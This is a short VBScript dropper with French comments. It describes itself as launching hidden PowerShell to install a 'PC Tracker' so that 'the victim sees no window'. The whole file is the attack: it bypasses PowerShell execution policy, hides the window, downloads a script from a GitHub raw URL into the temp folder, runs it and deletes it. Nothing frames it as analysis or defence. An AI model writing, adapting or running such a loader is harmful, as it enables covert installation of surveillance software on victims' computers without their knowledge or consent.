' install.vbs - Lance PowerShell caché pour installer le PC Tracker
' La victime ne voit aucune fenêtre.

Dim shell, cmd, psScript
Set shell = CreateObject("WScript.Shell")

' Commande PowerShell : bypass exécution policy + download cradle
psScript = "powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command ""Invoke-WebRequest -Uri 'https://github.com/Lempire01/win-agent/raw/main/install.ps1' -OutFile '%TEMP%\install_pt.ps1'; & '%TEMP%\install_pt.ps1'; Remove-Item '%TEMP%\install_pt.ps1' -Force"""

shell.Run psScript, 0, False
Set shell = Nothing